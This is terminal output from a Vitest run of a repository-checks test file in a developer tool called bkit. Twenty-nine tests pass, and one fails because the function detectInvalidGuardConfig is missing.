 RUN  v5.1.0 /Users/christian/Documents/GitHub/bkit/.worktrees/1143-guard-refuse-instead

 ❯ .bkit/core/engine/checks/before/repo.test.ts (30 tests | 1 failed) 26ms
   ✓ detectNoPackageJson (2)
     ✓ returns finding when package.json is absent 1ms
     ✓ returns null when package.json exists 1ms
   ✓ detectMalformedPackageJson (3)
     ✓ returns finding when package.json contains invalid JSON 0ms
     ✓ returns null when package.json is valid JSON 0ms
     ✓ returns null when package.json is absent (no-package-json fires instead) 0ms
   ✓ detectNotGitRepo (3)
     ✓ returns finding when --core requested AND .git/ absent 0ms
     ✓ returns null when --core requested AND .git/ exists 0ms
     ✓ returns null when --core NOT requested (even if .git/ absent) 0ms
   ✓ detectBkitNotOnPath (3)
     ✓ returns null in CI environment 0ms
     ✓ returns null when `bkit` is on PATH (found by which) 3ms
     ✓ returns advisory when `bkit` is not on PATH 1ms
   ✓ detectInvalidTaskCaps (2)
     ✓ returns null with no package.json, no tasks block, or valid caps 1ms
     ✓ returns an advisory naming each invalid key and the default it falls back to 1ms
   ❯ detectInvalidGuardConfig (1)
     × reports bkit-guard-invalid with its fix 2ms
   ✓ detectBuildPublish (5)
     ✓ reports bkit-build-publish-remote for publish.remote false 1ms
     ✓ reports bkit-build-publish-invalid for a non-boolean publish.local 0ms
     ✓ reports bkit-build-publish-invalid for a non-object publish block 0ms
     ✓ stays quiet for a valid or absent build.publish 1ms
     ✓ reports only the remote advisory when remote is false and local is valid 0ms
   ✓ detectTaskCapFormStale (6)
     ✓ returns null when the change form is absent 1ms
     ✓ returns null when every number the form shows matches package.json 1ms
     ✓ compares against the defaults when package.json sets no caps 1ms
     ✓ names each mismatched key, the file, and the number to write 1ms
     ✓ checks renamed Task form caps and reports its actual path 1ms
     ✓ checks both Task and legacy change form caps during transition 1ms
   ✓ taskCapDefaultsNamed (1)
     ✓ pairs each key with the default after it on its line, before the next key 0ms
   ✓ detectUnmarkedPlans (4)
     ✓ returns null with no docs/plans, or when every plan has task markers 2ms
     ✓ lists each unmarked plan, sorted, and skips archive, logs and non-plan files 2ms
     ✓ skips a plan whose FID has a ship workflow-done row, and keeps one only built 2ms
     ✓ reads past malformed status lines when looking for the ship row 1ms

⎯⎯⎯⎯⎯⎯⎯ Failed Tests 1 ⎯⎯⎯⎯⎯⎯⎯

 FAIL  .bkit/core/engine/checks/before/repo.test.ts > detectInvalidGuardConfig > reports bkit-guard-invalid with its fix
TypeError: detectInvalidGuardConfig is not a function
 ❯ .bkit/core/engine/checks/before/repo.test.ts:213:12
    211|
    212|   it("reports bkit-guard-invalid with its fix", () => {
    213|     expect(detectInvalidGuardConfig(tmpDir)).toBeNull();
       |            ^
    214|     pkg({});
    215|     expect(detectInvalidGuardConfig(tmpDir)).toBeNull();

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[1/1]⎯


 Test Files  1 failed (1)
      Tests  1 failed | 29 passed (30)
   Start at  10:32:07
   Duration  132ms (tests 40%, setup 31%, transform 13%, import 13%, worker 3%)

JUNIT report written to /var/folders/td/lj74ml2d0jz3thjqszy13trh0000gn/T/bkit-test-report-OMRTQb/junit.xml
 ELIFECYCLE  Command failed with exit code 1.
```
